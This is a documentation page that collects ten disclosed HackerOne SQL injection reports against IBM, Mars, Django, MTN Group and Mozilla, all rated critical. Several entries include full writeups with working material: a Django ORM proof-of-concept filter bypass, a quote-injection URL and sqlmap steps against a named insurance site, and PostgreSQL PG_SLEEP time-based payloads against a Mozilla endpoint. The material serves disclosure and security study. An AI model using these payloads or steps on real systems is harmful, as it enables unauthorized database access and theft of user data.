---
title: "SQL Injection"
description: "10 disclosed SQL Injection reports."
sidebar:
  order: 2
  badge:
    text: "10"
---

**10** disclosed reports classified as **SQL Injection**.

Severity breakdown: <span class="sev sev-critical">critical</span> 10

### [SQL Injection vulnerability found on ibm.com endpoint](https://hackerone.com/reports/3578842)

<span class="sev sev-critical">critical</span> **IBM** by cr3ckerxploit · HackerOne · disclosed 2026-03-12

A SQL injection vulnerability was found on an ibm.com endpoint. The vulnerability was reported to IBM, analyzed, and remediated.

---

### [SQLi At `███████` via `theme_name`](https://hackerone.com/reports/3293803)

<span class="sev sev-critical">critical</span> **Mars** by 4ksh3ye · HackerOne · disclosed 2026-02-24

A SQL injection vulnerability was discovered in a web application's theme selection endpoint through the "theme_name" parameter. Using SQLMap, the vulnerability was demonstrated to be exploitable through both error-based and time-based blind injection attacks against a MySQL database (version 5.1 or newer). The exploitation successfully enumerated several databases, including sensitive repositories for authentication, payment, and security data. The development team implemented fixes using parameterized queries and input validation, and post-remediation testing confirmed the vulnerability was fully resolved.

---

### [SQLi at █████ parameter](https://hackerone.com/reports/3277276)

<span class="sev sev-critical">critical</span> **Mars** by scriptsavvy · HackerOne · disclosed 2026-02-24

A SQL injection vulnerability was discovered in an items endpoint that accepted unauthenticated POST requests without CSRF validation. The vulnerability allowed execution of arbitrary SQL commands and extraction of database metadata. Additional security issues included stored XSS through the description parameter and lack of authentication controls. The vulnerability was promptly remediated by the security team.

---

### [SQL injection identified on IBM endpoint.](https://hackerone.com/reports/2830573)

<span class="sev sev-critical">critical</span> **IBM** by rakibhqsec7 · HackerOne · disclosed 2026-01-07

SQL injection vulnerability was identified on an IBM endpoint. The issue was reported to IBM, analyzed, and remediated.

---

### [SQL Injection in Django ORM via Unvalidated `_connector` in Q Objects](https://hackerone.com/reports/3335709)

<span class="sev sev-critical">critical</span> **Django** by cyberstan · HackerOne · disclosed 2025-11-06

A critical SQL injection vulnerability was discovered in the Django ORM's handling of Q objects. The internal WhereNode.as_sql method used unsafe string formatting to inject the query connector, which could be controlled by an attacker through the _connector key when creating a Q object. This allowed arbitrary SQL to be injected into the WHERE clause, bypassing the ORM's parameterization safeguards.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
### Summary

A **critical** SQL injection vulnerability exists in the Django ORM's handling of `Q` objects. The internal `WhereNode.as_sql` method uses unsafe string formatting to inject the query connector (e.g., 'AND') into the raw SQL query. An attacker can control this connector value via the `_connector` key when a `Q` object is created using dictionary unpacking (e.g., `Q(**user_input)`). This allows the attacker to inject arbitrary SQL into the `WHERE` clause, completely bypassing the ORM's parameterization safeguards, leading to filter bypass and full data exfiltration from the queried model.

---

### Vulnerability Details

The root cause of the vulnerability is in `django/db/models/sql/where.py` within the `WhereNode.as_sql` method. This method is responsible for joining multiple filter conditions together. The code uses unsafe string formatting to insert the connector:

ʼʼʼpython
# Simplified representation of the vulnerable code in WhereNode.as_sql
conn = ' %s ' % self.connector
ʼʼʼ

The method does not perform any validation or sanitization on the `self.connector` attribute before embedding it into the query. The framework allows a developer to specify this connector via the `_connector` argument when initializing a `Q` object. A common pattern in applications with complex filtering, such as those with a search API, is to accept a dictionary of filters and unpack it directly. This pattern is highly vulnerable:

ʼʼʼpython
# An example of a vulnerable application pattern
filter_dictionary = request.json.get('filters', {{}})
query = Q(**filter_dictionary) # VULNERABLE LINE
results = User.objects.filter(query)
ʼʼʼ

If an attacker controls the contents of `filter_dictionary`, they can insert a `_connector` key with a malicious SQL payload. This payload is then injected directly into the query's structure.

---

### POC

1. First create a new django project and the app. Also make sure you add the webapp to the installed apps within settings.py.
ʼʼʼbash
django-admin startproject sqli .
python manage.py startapp webapp
ʼʼʼ
ʼʼʼpython
# sqli/settings.py

INSTALLED_APPS = [
    'django.contrib.admin',
    'django.contrib.auth',
    'django.contrib.contenttypes',
    'django.contrib.sessions',
    'django.contrib.messages',
    'django.contrib.staticfiles',
    'webapp',  # <-- Add this
]
ʼʼʼ

2. Then create a management/commands folder inside your webapp directory and create two empty __init__.py file in both the management and commands directory.


3. After this create a file called poc.py in the management/commands directory and add this code:

ʼʼʼpython
from django.core.management.base import BaseCommand
from django.db.models import Q
from webapp.models import User
from django.db import connection

def process_vulnerable_request(search_dict):
    """
    This function simulates a VULNERABLE part of an application.
    
    It takes a dictionary of filters (as if from a JSON API request)
    and uses unpacking pattern without validating the keys.
    """
    print("--> Entering vulnerable function: Q(**search_dict)")
    # THE VULNERABLE LINE: Unpacking a user-controlled dictionary.
    query = Q(**search_dict)
    return User.objects.filter(query)


class Command(BaseCommand):
    help = "Demonstrates a realistic SQLi PoC via Q object's **kwargs unpacking"

    def handle(self, *args, **options):
        # 1. SETUP
        User.objects.all().delete()
        User.objects.create(username="alice", is_admin=False)
        User.objects.create(username="root", is_admin=True)
        self.stdout.write("Sample users created: 'alice' (non-admin) and 'root' (admin)")
        self.stdout.write("-" * 40)

        # 2. THE MALICIOUS PAYLOAD
        # This dictionary simulates a JSON payload sent by an attacker. It looks
        # like a legitimate filter request, but it includes the malicious key.
        malicious_user_payload = {
            "is_admin": False,
            "username": "nonexistent_user",
            "_connector": ") OR 1=1 OR ("
        }
        self.stdout.write(f"Simulating malicious user payload:\n{malicious_user_payload}")
        self.stdout.write("-" * 40)

        # 3. EXECUTING THE VULNERABLE CODE
        # We pass the attacker's dictionary to the vulnerable function.
        queryset = process_vulnerable_request(malicious_user_payload)
        self.stdout.write("-" * 40)

        # 4. THE PROOF
        compiler = queryset.query.get_compiler(using='default')
        sql, params = compiler.as_sql()
        self.stdout.write(self.style.SQL_KEYWORD("Generated SQL:"))
        self.stdout.write(sql % tuple(f"'{p}'" for p in params))
        self.stdout.write("-" * 40)
        
        # 5. THE IMPACT
        self.stdout.write("Query Results:")
        results = list(queryset)
        for user in results:
            self.stdout.write(f"  - Found user: {user}")
        if any(user.is_admin for user in results):
            self.stdout.write(self.style.SUCCESS("\n SUCCESS: The filter was bypassed via dictionary unpacking! The admin user was returned."))
        else:
            self.stdout.write(self.style.ERROR("\n- FAILED: The injection did not bypass the filter."))

ʼʼʼ

4. Then modify models.py to add an example user model.
ʼʼʼpython
# models.py

from django.db import models

class User(models.Model):
    username = models.CharField(max_length=100)
    is_admin = models.BooleanField(default=False)

    def __str__(self):
        return f"{self.username} (Admin: {self.is_admin})"
ʼʼʼ

5. This is all the code required next simply run the following commands to migrate the database and run the poc.
ʼʼʼbash
python manage.py makemigrations
python manage.py migrate
python manage.py poc

ʼʼʼ

6. The ouput of this code will highlight the bug as it allows the sql injection and prints out the users in the table. It will also display the final query highlighting the vulnerability. Example expected ouput can be seen below.
ʼʼʼtext

Sample users created: 'alice' (non-admin) and 'root' (admin)
----------------------------------------
Simulating malicious user payload:
{'is_admin': False, 'username': 'nonexistent_user', '_connector': ') OR 1=1 OR ('}
----------------------------------------
--> Entering vulnerable function: Q(**search_dict)
----------------------------------------
Generated SQL:
SELECT "webapp_user"."id", "webapp_user"."username", "webapp_user"."is_admin" FROM "webapp_user" WHERE (NOT "webapp_user"."is_admin" ) OR 1=1 OR ( "webapp_user"."username" = 'nonexistent_user')
----------------------------------------
Query Results:
  - Found user: alice (Admin: False)
  - Found user: root (Admin: True)

 SUCCESS: The filter was bypassed via dictionary unpacking! The admin user was returned.
ʼʼʼ

---

### Suggested Remediation

The root cause is the trust placed in the `_connector` string. The vulnerability can be patched by validating the connector value against a strict allow-list before it is used for string formatting.

**Proposed Patch (`django/db/models/sql/where.py`):**
ʼʼʼpython
# In WhereNode.as_sql method...

def as_sql(self, compiler, connection):
    # Add this validation at the beginning of the method
    if self.connector not in ('AND', 'OR'):
        raise ValueError(
            f"Invalid connector '{{self.connector}}'. Must be 'AND' or 'OR'."
        )
    
    # ... (rest of the method proceeds as normal)
    conn = ' %s ' % self.connector
    # ...
ʼʼʼ

## Impact

### Impact

The impact of this vulnerability is **critical**. An attacker who can control the keys of a dictionary used to filter a model can:
-   **Bypass Access Controls:** Retrieve any and all records from the queried table by injecting a condition that is always true (e.g., `OR 1=1`), thereby bypassing all other filters in the `WHERE` clause.
-   **Exfiltrate Sensitive Data:** An attacker can leak the data of all users, including administrators, from a users table. This applies to any model exposed via a vulnerable filter.
-   **Degrade Performance:** A complex injected SQL payload could potentially be used to cause a Denial-of-Service condition by overloading the database.
```

</details>

---

### [SQL Injection when using FilteredRelation](https://hackerone.com/reports/3292573)

<span class="sev sev-critical">critical</span> **Django** by eyalsec · HackerOne · disclosed 2025-09-15

A SQL injection vulnerability was discovered in the Django framework when using the FilteredRelation feature. The vulnerability was located in the tests/filtered_relation/tests.py file. The vulnerability allowed an attacker to inject malicious SQL code through the user_data parameter used in the FilteredRelation and select_related functions.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
Hi Django team :)

Vulnerability location:
https://github.com/django/django/blob/main/tests/filtered_relation/tests.py#L124

You may create my POC function above the "test_select_related_foreign_key" function:
ʼʼʼ
    def test_select_related_foreign_key_sqli(self):
        user_data = "author_join2\""

        qs = (
            Book.objects.annotate(**{
                user_data: FilteredRelation("author"),
        })
            .select_related(user_data)
        )

        qs._fetch_all()
ʼʼʼ

SQL Query:
`SELECT "filtered_relation_book"."id", "filtered_relation_book"."title", "filtered_relation_book"."author_id", "filtered_relation_book"."editor_id", "filtered_relation_book"."number_editor", "filtered_relation_book"."editor_number", "filtered_relation_book"."state", author_join2"."id", author_join2"."name", author_join2"."content_type_id", author_join2"."object_id" FROM "filtered_relation_book" INNER JOIN "filtered_relation_author" author_join2" ON ("filtered_relation_book"."author_id" = author_join2"."id")`

{F4660052}

To execute the SQLI  you may run:
`python3 django/tests/runtests.py filtered_relation.tests.FilteredRelationTests.test_select_related_foreign_key_sqli`

## Impact

The impact is direct SQL Injection for any user with access to `select_related(` as above.

I hope you have a great day!!!

Eyal :)
```

</details>

---

### [SQLi \| in URL paths](https://hackerone.com/reports/2958619)

<span class="sev sev-critical">critical</span> **MTN Group** by almuntadhar0x01 · HackerOne · disclosed 2025-03-06

The vulnerability summary is as follows:

A SQL injection vulnerability was discovered in the customerId parameter of the URL path. The vulnerability was demonstrated by adding a quote in the customerId parameter, which resulted in an error indicating that the application was vulnerable to SQL injection attacks. Exploitation of this vulnerability could have allowed an attacker to access and download the database, potentially exposing user information.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
## Summary:
A SQL Injection vulnerability was discovered in the customerId parameter of the URL path:
`███████`
We can observe this by adding a little quote in the customerId:
█████████
which will show the following error, indicating that its vulnerable to SQL Commands Injection:
███████

## Steps To Reproduce:
We can use any SQL Commend here, by just closing the Statement ( putting `')` and then use a command and also we make sure to make the rest as a comment, here is a basic SQL command i used:
███████
or we can use tools like SQLmap to get access to the database, here is the command i used:
ʼʼʼ
sqlmap -u "██████
ʼʼʼ
██████

## Impact

## Summary:

An attacker can exploit this to dump and download the database, Which will give them access to user informations.
```

</details>

---

### [SQL injection in URL path leads to Database Access](https://hackerone.com/reports/2633959)

<span class="sev sev-critical">critical</span> **MTN Group** by tinopreter · HackerOne · disclosed 2025-01-08

The application https://corporate.admyntec.co.za/ was found to have an SQL injection vulnerability in its URL paths. User IDs, organization numbers, and other sensitive information were stored in the backend database without proper sanitization, allowing an attacker to exploit the vulnerability and potentially gain unauthorized access to the database.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
## Summary:
The application https://corporate.admyntec.co.za/ application has an SQL injection in the URL paths since it takes the ID numbers in there and insert them directly into the backend SQL query without sanitizing them. In the registration, user ID number(Passport or National ID), Organization number are requested, as well as relevant docs. These are all stored in the backend Database.

https://corporate.admyntec.co.za/customerInsurance/newCustomerStep8/userId/868878/customerId/732562'/contactPersonId/0

## Steps To Reproduce:

  1. Using the URL generated when we get displayed the Insurance.   

{F3484515}  

  2. Introduce a single quote next to the customerId number and you realize this breaks the backend query.

ʼʼʼ
https://corporate.admyntec.co.za/customerInsurance/newCustomerStep8/userId/868878/customerId/732562'/contactPersonId/0  
ʼʼʼ
{F3484523}  
  3. Send this URL to any SQL epxloitation tool like SQLmap, Add an asterisk to the customerId number to tell the tool that's the injection point.  We can dump the database now.

{F3484537}  

##Please Note That This Occurs throughout many URL paths in the application.

#Recommendation
If you are taking parameters and inserting them into the backend SQL query, sanitize them to do away with any special characters attached to them.

Consider putting the application behind a WAF to make a potential SQLi vulnerability exploitation a bit tedious for an attacker.

## Impact

An attacker can exploit this to dump and download the backend database. This will give them access user information.
```

</details>

---

### [Blind SQL Injection on █████ via URI Path](https://hackerone.com/reports/2266081)

<span class="sev sev-critical">critical</span> **Mars** by stuux · HackerOne · disclosed 2024-02-14

The vulnerability involved a time-based SQL injection attack on the target system via the URI path. The attack capitalized on vulnerabilities in the application's interactions with the database, allowing the attacker to extract information by purposefully delaying database processing and observing the application's response time.

---

### [SQL Injection on prod.oidc-proxy.prod.webservices.mozgcp.net via invite_code parameter - Mozilla social inscription](https://hackerone.com/reports/2209130)

<span class="sev sev-critical">critical</span> **Mozilla** by supr4s · HackerOne · disclosed 2024-01-30

A SQL injection vulnerability was found in the invite_code parameter on prod.oidc-proxy.prod.webservices.mozgcp.net during Mozilla social inscription. Adding quotes to the parameter revealed the issue. A time-based blind payload confirmed the vulnerability, allowing arbitrary SQL queries. This could enable reading sensitive data, modifying data, and executing code.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
Hi everyone,

Hope you are well ! 

I wanted to play on [https://mozilla.social](https://mozilla.social), however this requires a user account and an invitation code as it's not open to the public. When entering an invitation code, the user is redirected to `prod.oidc-proxy.prod.webservices.mozgcp.net`.

{F2773206}

Playing around with what's on offer, I've noticed that the `invite_code` parameter is vulnerable to a PostgreSQL injection.

## Steps To Reproduce:

During registration, the following POST request is made : 

ʼʼʼ
POST /interaction/KTTbkN8LaJgYIb7fIwPYX/signup HTTP/2
Host: prod.oidc-proxy.prod.webservices.mozgcp.net
Cookie: <session_cookies>
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.9999.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: fr,fr-FR;q=0.8,en-US;q=0.5,en;q=0.3
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 119
Origin: null
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Sec-Ch-Ua-Platform: "macOS"
Sec-Ch-Ua: "Google Chrome";v="103", "Chromium";v="103", "Not=A?Brand";v="24"
Sec-Ch-Ua-Mobile: ?0
Te: trailers

handle=xxx&display_name=xxx&invite_code=xxx-&age=25&terms=on&rules=on
ʼʼʼ

Adding a single quote to the `invite_code` parameter returns a 500 error, and adding a second quote returns a 200. **Red flag**

After a few tests, here is a time-based blind payload to confirm the vulnerability : 

ʼʼʼ
invite_code=xxx');(SELECT 4564 FROM PG_SLEEP(5))--
ʼʼʼ

{F2773210}

Confirm with the response from the server - which takes 5 seconds to reply.

Now, 10 seconds : 

ʼʼʼ
invite_code=xxx');(SELECT 4564 FROM PG_SLEEP(10))--
ʼʼʼ

{F2773214}

Same here, 10 secs before getting an answer.

20 sec : 

ʼʼʼ
invite_code=xxx');(SELECT 4564 FROM PG_SLEEP(20))--
ʼʼʼ

{F2773218}

etc.

## Impact

From [OWASP](https://owasp.org/www-community/attacks/SQL_Injection) : 

> A SQL injection attack consists of insertion or “injection” of a SQL query via the input data from the client to the application. A successful SQL injection exploit can read sensitive data from the database, modify database data (Insert/Update/Delete), execute administration operations on the database (such as shutdown the DBMS), recover the content of a given file present on the DBMS file system and in some cases issue commands to the operating system. SQL injection attacks are a type of injection attack, in which SQL commands are injected into data-plane input in order to affect the execution of predefined SQL commands.

I'm working on a data exfiltration and will update the report as needed.

Looking forward to exchanging.

Regards,
Supr4s
```

</details>

---
